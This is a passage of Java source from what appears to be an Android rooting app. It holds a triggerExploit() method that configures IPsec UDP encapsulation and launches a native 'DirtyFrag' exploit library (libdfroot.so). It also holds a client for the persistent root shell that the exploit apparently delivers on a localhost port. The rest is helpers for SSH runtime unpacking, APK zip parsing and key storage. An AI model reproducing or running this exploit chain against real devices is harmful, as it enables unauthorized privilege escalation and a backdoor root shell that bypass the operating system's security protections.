                    + "echo \"gzip: $(command -v gzip || echo none)\"; "
                    + "echo \"tar: $(command -v tar || echo none)\"; "
                    + "echo \"unzip: $(command -v unzip || echo none)\"; "
                    + "head -c 4 " + TGT + " 2>/dev/null | od -An -tx1; "
                    + "echo \"apk: $(ls -l '" + apk + "' 2>&1 | tail -1)\"", 12000);
            throw new IOException("解包失败(" + r.trim() + ")。\n"
                    + "先手动预置一次再试（最稳）：\n  adb push app/assets/sshruntime.tar.gz "
                    + STAGED_RUNTIME + "\n或检查下面诊断：\n" + diag);
        }

    }

    /** Interactive root shell access: sends one command + marker, returns output. */
    /* ---- 常驻 root 会话 ----
     * v6 交付的 shell 是 execve 起来的，envp 为空（没有 PATH / ANDROID_ROOT / ANDROID_DATA），
     * 而 pm/am/dpm/cmd 这类 /system/bin 下的 shell 包装脚本依赖 PATH 找 cmd，
     * 所以之前表现为「(no output)」。同时 rootExec 每条命令新建一条 socket ⇒ 每个命令都是
     * 全新的 sh ⇒ cd / 变量 / 工作目录必然不保留。这里改成单连接多次命令。
     */
    private static final String ENV_PRE =
            // 关提示符与 job control：否则 sh -i 会把 "sh-1.32$ " 之类喷进我们的捕获输出
            "PS1=; PS2=; set +m 2>/dev/null; "
            + "PATH=/product/bin:/apex/com.android.runtime/bin:/system/bin:/system/xbin:/vendor/bin:/sbin:$PATH; "
          + "ANDROID_ROOT=/system; ANDROID_DATA=/data; ANDROID_ASSETS=/system/app; "
          + "ANDROID_ART_ROOT=/apex/com.android.art; ANDROID_I18N_ROOT=/apex/com.android.i18n; "
          + "ANDROID_TZDATA_ROOT=/apex/com.android.tzdata; EXTERNAL_STORAGE=/storage/emulated/0; "
          + "ASEC_MOUNTPOINT=/mnt/asec; DOWNLOAD_CACHE=/data/cache; "
          + "HOME=/data/local/tmp; TMPDIR=/data/local/tmp/d; "
          + "BOOTCLASSPATH=/apex/com.android.art/javalib/core-oj.jar:"
              + "/apex/com.android.art/javalib/core-libart.jar:"
              + "/apex/com.android.art/javalib/okhttp.jar:"
              + "/apex/com.android.art/javalib/bouncycastle.jar:"
              + "/apex/com.android.art/javalib/apache-xml.jar:"
              + "/system/framework/framework.jar:/system/framework/services.jar; "
          + "export PATH ANDROID_ROOT ANDROID_DATA ANDROID_ASSETS ANDROID_ART_ROOT "
          + "ANDROID_I18N_ROOT ANDROID_TZDATA_ROOT EXTERNAL_STORAGE ASEC_MOUNTPOINT "
          + "DOWNLOAD_CACHE HOME TMPDIR BOOTCLASSPATH; ";

    private Socket rSock;
    private InputStream rIn;
    private OutputStream rOut;
    private boolean sessStale;

    private void sessCloseQuiet() {
        if (rSock != null) { try { rSock.close(); } catch (Exception ignored) {} rSock = null; }
        rIn = null; rOut = null; sessStale = false;
    }

    /** 打开（或复用）到 v6 交付 shell 的持久会话。返回 false 表示退回一次性模式。 */
    private boolean sessOpen() {
        if (rSock != null && rSock.isConnected() && !rSock.isClosed() && rOut != null) return true;
        sessCloseQuiet();
        try {
            Socket s = new Socket();
            s.connect(new InetSocketAddress("127.0.0.1", ROOT_PORT), 1500);
            rSock = s; rIn = s.getInputStream(); rOut = s.getOutputStream();
            // 会话开头：补环境 + 固定工作目录（cd 到 SSH 运行时目录，没有就在 /）
            rOut.write((ENV_PRE + "cd " + RUNTIME_DIR + " 2>/dev/null || cd /;\n").getBytes(StandardCharsets.UTF_8));
            rOut.flush();
            return true;
        } catch (Exception e) {
            sessCloseQuiet();
            return false;
        }
    }

    /** 强制下条命令重开会话（比如刚才跑了会吞 stdin 的交互命令）。 */
    void resetRootSession() { sessCloseQuiet(); }

    private String rootExec(String cmd, int timeoutMs) throws IOException {
        if (sessOpen()) {
            try {
                String out = rootExecOn(cmd, timeoutMs, rOut, rIn, rSock);
                if (sessStale) {            // 上一句还没结束（吞了 stdin / 超时）→ 丢弃会话
                    sessStale = false;
                    sessCloseQuiet();
                    appendLog("[i] 会话已重置（上一条命令超时或占用了标准输入）");
                }
                return out;
            } catch (IOException e) {
                sessCloseQuiet();           // 连不上/对端断开 → 下条命令自动重开
            }
        }
        Socket one = new Socket();          // 一次性回退：同样带环境，至少保证 pm/am/dpm 可用
        try {
            one.connect(new InetSocketAddress("127.0.0.1", ROOT_PORT), 1500);
            return rootExecOn(ENV_PRE + "cd /;\n" + cmd, timeoutMs,
                    one.getOutputStream(), one.getInputStream(), one);
        } finally {
            try { one.close(); } catch (Exception ignored) {}
        }
    }

    private String rootExecOn(String fullCmd, int timeoutMs, OutputStream os,
                              InputStream is, Socket s) throws IOException {
        s.setSoTimeout(timeoutMs);
        String marker = "__MT" + Long.toHexString(System.nanoTime()) + "__END\n";
        String needle = marker.substring(0, marker.length() - 1);
        os.write((fullCmd + "\necho '" + marker + "'\n").getBytes(StandardCharsets.UTF_8));
        os.flush();
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        boolean gotMarker = false;
        while (!gotMarker) {
            int n;
            try {
                n = is.read(buf);
            } catch (SocketTimeoutException te) {
                sessStale = true;          // 有未读输出挂在流里，会话不可信
                break;
            } catch (IOException e) {
                if (bos.size() == 0) throw e;  // 连接废了 → 让外层重开会话
                break;
            }
            if (n < 0) break;
            bos.write(buf, 0, n);
            String cur = new String(bos.toByteArray(), StandardCharsets.UTF_8);
            int k = cur.lastIndexOf(needle);
            if (k >= 0) { gotMarker = true; bos.reset(); bos.write(cur.substring(0, k).getBytes(StandardCharsets.UTF_8)); }
        }
        String outAll = new String(bos.toByteArray(), StandardCharsets.UTF_8);
        int z = outAll.indexOf(needle);
        if (z >= 0) outAll = outAll.substring(0, z);
        return outAll;
    }

    /** Trigger DirtyFrag: set up IPsec encap + run the patched libdfroot.so. */
    private String triggerExploit() throws Exception {
        File so = new File(getApplicationInfo().nativeLibraryDir, "libdfroot.so");
        if (!so.exists()) throw new IOException("缺少 libdfroot.so");
        IpSecManager ipsec = (IpSecManager) getSystemService("ipsec");
        if (ipsec == null) throw new IOException("IpSecManager 不可用");

        IpSecManager.UdpEncapsulationSocket udp = ipsec.openUdpEncapsulationSocket();
        IpSecManager.SecurityParameterIndex spi = null;
        IpSecTransform transform = null;
        try {
            InetAddress lo = InetAddress.getByName("127.0.0.1");
            spi = ipsec.allocateSecurityParameterIndex(lo);
            byte[] key = new byte[32];
            new SecureRandom().nextBytes(key);
            int localPort;
            java.net.DatagramSocket ds = new java.net.DatagramSocket();
            localPort = ds.getLocalPort();
            ds.close();
            transform = new IpSecTransform.Builder(this)
                    .setEncryption(new IpSecAlgorithm("cbc(aes)", key))
                    .setIpv4Encapsulation(udp, localPort)
                    .buildTransportModeTransform(lo, spi);

            ProcessBuilder pb = new ProcessBuilder(
                    so.getAbsolutePath(),
                    "--encap-port", String.valueOf(udp.getPort()),
                    "--sender-port", String.valueOf(localPort),
                    "--spi", Integer.toUnsignedString(spi.getSpi()),
                    "--aes-key", hex(key));
            pb.redirectErrorStream(true);
            Process p = pb.start();
            StringBuilder sb = new StringBuilder();
            byte[] b = new byte[1024];
            InputStream in = p.getInputStream();
            int n;
            while ((n = in.read(b)) > 0) {
                sb.append(new String(b, 0, n, StandardCharsets.UTF_8));
            }
            int rc = p.waitFor();
            return "rc=" + rc + (sb.length() > 0 ? " " + sb.toString().trim() : "");
        } finally {
            try { if (transform != null) transform.close(); } catch (Exception ignored) {}
            try { if (spi != null) spi.close(); } catch (Exception ignored) {}
            try { udp.close(); } catch (Exception ignored) {}
        }
    }

    /**
     * Locate a STORED (uncompressed) entry in the APK zip.
     * Returns {dataOffset, compressedSize}, or null if missing / not stored.
     */
    private static String lastZipDiag = "";

    private static long[] findStoredEntry(File apk, String name) throws IOException {
        lastZipDiag = "";
        RandomAccessFile f = new RandomAccessFile(apk, "r");
        try {
            long len = f.length();
            int tailLen = (int) Math.min(len, 65557L);
            byte[] tail = new byte[tailLen];
            f.seek(len - tailLen);
            f.readFully(tail);
            int eocd = -1;
            for (int i = tailLen - 22; i >= 4; i--) {
                if (tail[i] == 0x50 && tail[i + 1] == 0x4B && tail[i + 2] == 5 && tail[i + 3] == 6) {
                    int commentLen = le16(tail, i + 20);
                    if (i + 22 + commentLen == tailLen) { eocd = i; break; }
                }
            }
            if (eocd < 0) { lastZipDiag = "no EOCD"; return null; }
            long cdOff = le32(tail, eocd + 16);
            long cdSize = le32(tail, eocd + 12);
            if (cdOff == 0xFFFFFFFFL || cdSize == 0xFFFFFFFFL) {
                lastZipDiag = "zip64 未支持"; return null;        // 重打包工具常切 zip64
            }
            if (cdSize <= 0 || cdSize > 4L * 1024 * 1024 || cdOff + cdSize > len) {
                lastZipDiag = "CD 越界"; return null;
            }
            byte[] cd = new byte[(int) cdSize];
            f.seek(cdOff);
            f.readFully(cd);
            byte[] want = name.getBytes(StandardCharsets.UTF_8);
            int p = 0;
            while (p + 46 <= cd.length && le32(cd, p) == 0x02014b50L) {
                int method = le16(cd, p + 10);
                long csize = le32(cd, p + 20);
                int nlen = le16(cd, p + 28);
                int elen = le16(cd, p + 30);
                int clen = le16(cd, p + 32);
                long lo = le32(cd, p + 42);
                if (p + 46 + nlen <= cd.length && regionEquals(cd, p + 46, want)) {
                    if (method != 0) {
                        // assets 被安装器重新压缩了 —— 1.1 的误报就是从这里出来的
                        lastZipDiag = "method=" + method + "(deflated)"; return null;
                    }
                    byte[] lh = new byte[30];
                    f.seek(lo);
                    f.readFully(lh);
                    if (le32(lh, 0) != 0x04034b50L) {
                        // 签名块移位 / 重打包导致 CD 里的 local header 偏移失效
                        lastZipDiag = "bad local hdr @" + Long.toHexString(lo); return null;
                    }
                    long data = lo + 30 + le16(lh, 26) + le16(lh, 28);
                    if (data + csize > len) { lastZipDiag = "data 越界"; return null; }
                    return new long[]{data, csize};
                }
                p += 46 + nlen + elen + clen;
            }
            lastZipDiag = "no entry"; return null;
        } finally {
            try { f.close(); } catch (Exception ignored) {}
        }
    }

    private static long le32(byte[] b, int o) {
        return (b[o] & 0xffL) | ((b[o + 1] & 0xffL) << 8)
                | ((b[o + 2] & 0xffL) << 16) | ((b[o + 3] & 0xffL) << 24);
    }

    private static int le16(byte[] b, int o) {
        return (b[o] & 0xff) | ((b[o + 1] & 0xff) << 8);
    }

    private static boolean regionEquals(byte[] b, int o, byte[] w) {
        if (o + w.length > b.length) return false;
        for (int i = 0; i < w.length; i++) if (b[o + i] != w[i]) return false;
        return true;
    }

    // ---------------------------------------------------------------- helpers

    private SharedPreferences prefs() {
        return getSharedPreferences("mtroot", MODE_PRIVATE);
    }

    private static String genPassword() {
        SecureRandom r = new SecureRandom();
        StringBuilder sb = new StringBuilder(12);
        for (int i = 0; i < 12; i++) sb.append(PW_CHARS.charAt(r.nextInt(PW_CHARS.length())));
        return sb.toString();
    }

    /** FNV-1a 64-bit of the password as 16 lowercase hex chars (matches the stub in libtermux-auth.so). */
    private static String pwHashHex(String pw) {
        long h = 0xcbf29ce484222325L;
        for (byte b : pw.getBytes(StandardCharsets.UTF_8)) {
            h ^= (b & 0xff);
            h *= 0x100000001b3L;
        }
        return String.format("%016x", h);
    }

    private File externalKeyFile() {
        File d = getExternalFilesDir(null);
        if (d == null) d = getFilesDir();
        return new File(d, "mtroot_id_ed25519");
    }

    private void savePrivateKey(String pem) throws IOException {
        writePrivate(externalKeyFile(), pem);
        writePrivate(new File(getFilesDir(), "mtroot_id_ed25519"), pem);
        appendLog("[*] 私钥已保存: " + externalKeyFile().getAbsolutePath()
                + "（" + pem.length() + " 字节）");
    }

    private void writePrivate(File f, String content) throws IOException {
        File parent = f.getParentFile();
        if (parent != null) parent.mkdirs();
        FileOutputStream fo = new FileOutputStream(f);
        try {
            fo.write(content.getBytes(StandardCharsets.UTF_8));
        } finally {
            fo.close();
        }
        f.setReadable(false, false);
        f.setReadable(true, true);
        f.setWritable(false, false);
        f.setWritable(true, true);
    }

    private String localIp() {
        try {
            Enumeration<NetworkInterface> ifs = NetworkInterface.getNetworkInterfaces();
            String fallback = null;
            while (ifs != null && ifs.hasMoreElements()) {
                NetworkInterface ni = ifs.nextElement();
                if (!ni.isUp() || ni.isLoopback()) continue;
                Enumeration<InetAddress> addrs = ni.getInetAddresses();
                while (addrs.hasMoreElements()) {
                    InetAddress a = addrs.nextElement();
                    if (a instanceof Inet4Address && !a.isLoopbackAddress()) {
                        if (a.isSiteLocalAddress()) return a.getHostAddress();
                        if (fallback == null) fallback = a.getHostAddress();
                    }
                }
            }
            return fallback != null ? fallback : "127.0.0.1";
        } catch (Exception e) {
            return "127.0.0.1";
        }
    }

    private static String hex(byte[] b) {
        StringBuilder sb = new StringBuilder(b.length * 2);
        for (byte v : b) sb.append(String.format("%02x", v & 0xff));
        return sb.toString();
    }
}
